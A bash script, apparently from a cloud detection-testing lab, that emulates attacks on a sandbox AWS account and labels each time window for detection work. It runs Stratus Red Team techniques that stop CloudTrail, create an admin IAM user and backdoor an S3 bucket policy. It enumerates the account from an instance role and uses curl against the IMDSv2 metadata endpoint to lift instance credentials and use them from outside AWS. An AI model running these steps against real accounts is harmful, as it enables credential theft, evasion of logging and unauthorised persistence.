#!/usr/bin/env bash
# Cloud attack techniques against the sandbox account.
#  - 4 Stratus Red Team techniques (Stratus builds and removes its own targets)
#  - 2 instance techniques run against lab-app itself, instead of Stratus's
#    versions, which build a NAT Gateway and an extra server (cost + vCPU limit)
# Usage: RUN_ID=attack-cloud-001 attacks/cloud/run-cloud.sh
source "$(dirname "$0")/../lib.sh"
guard_sandbox
pause() { sleep "${PAUSE:-90}"; }   # gap between techniques so they don't blur together

stratus_technique() {  # <stratus id> <mitre> <tactic> <description> <expected sources>
  local id=$1 mitre=$2 tactic=$3 desc=$4 sources=$5 s e
  stratus warmup "$id" >/dev/null           # target setup: outside the labelled window
  s=$(now); stratus detonate "$id" >/dev/null; e=$(now)
  label cloud-1 "$id" "$desc" "$mitre" "$tactic" "laptop:sso-admin" "aws-account" "$s" "$e" "$sources"
  pause
}

echo "== Stratus techniques"
stratus_technique aws.defense-evasion.cloudtrail-stop          T1685.002 defense-evasion   "Stop a CloudTrail trail"                    cloudtrail
stratus_technique aws.persistence.iam-create-admin-user        T1136.003 persistence       "Create an admin IAM user"                   cloudtrail
stratus_technique aws.exfiltration.s3-backdoor-bucket-policy   T1537     exfiltration      "Backdoor S3 bucket policy to outside acct" cloudtrail
stratus_technique aws.credential-access.ec2-get-password-data  T1552     credential-access "Mass ec2:GetPasswordData (denied)"          cloudtrail

echo "== Discovery from a compromised instance (lab-app's role)"
step=$(mktemp); trap 'rm -f "$step"' EXIT
cat > "$step" <<'X'
for c in "sts get-caller-identity" "s3 ls" "iam get-account-summary" "iam list-roles" "iam list-users" \
         "iam get-account-authorization-details" "ec2 describe-snapshots --owner-ids self" \
         "cloudtrail describe-trails" "guardduty list-detectors"; do
  aws --region us-west-2 $c >/dev/null 2>&1 && echo "allowed: $c" || echo "denied:  $c"
done
X
s=$(now); "$LAB_ROOT/scripts/ssm-run.sh" app "$step" | grep -E 'allowed|denied'; e=$(now)
label cloud-1 ec2-enumerate-from-instance "Discovery API calls with instance role" T1580 discovery "lab-app:instance-role" "aws-account" "$s" "$e" cloudtrail
pause

echo "== Steal lab-app's instance credentials via IMDSv2 and use them from this laptop"
cat > "$step" <<'X'
t=$(curl -s -X PUT http://169.254.169.254/latest/api/token -H 'X-aws-ec2-metadata-token-ttl-seconds: 300')
r=$(curl -s -H "X-aws-ec2-metadata-token: $t" http://169.254.169.254/latest/meta-data/iam/security-credentials/)
curl -s -H "X-aws-ec2-metadata-token: $t" "http://169.254.169.254/latest/meta-data/iam/security-credentials/$r" | base64 -w0; echo
X
s=$(now)
creds=$(AWS_PROFILE=$AWS_PROFILE "$LAB_ROOT/scripts/ssm-run.sh" app "$step" | grep -E '^[A-Za-z0-9+/=]{100,}' | head -1 | base64 -d)
# Use the stolen credentials outside AWS (in a subshell, never written to disk).
(
  unset AWS_PROFILE
  export AWS_ACCESS_KEY_ID=$(jq -r .AccessKeyId <<<"$creds") AWS_SECRET_ACCESS_KEY=$(jq -r .SecretAccessKey <<<"$creds") AWS_SESSION_TOKEN=$(jq -r .Token <<<"$creds")
  aws sts get-caller-identity --query Arn --output text | sed -E 's/[0-9]{12}/<acct>/'
  aws ec2 describe-instances --region us-west-2 --query 'length(Reservations)' --output text 2>&1 | tail -1 || true  # denied is expected
)
unset creds; e=$(now)
label cloud-1 ec2-steal-instance-credentials "Instance credentials used from outside AWS" T1552.005 credential-access "laptop:stolen-creds" "lab-app:instance-role" "$s" "$e" "cloudtrail|guardduty"

echo "labels: $LABELS"
echo "REMEMBER: stratus cleanup --all"
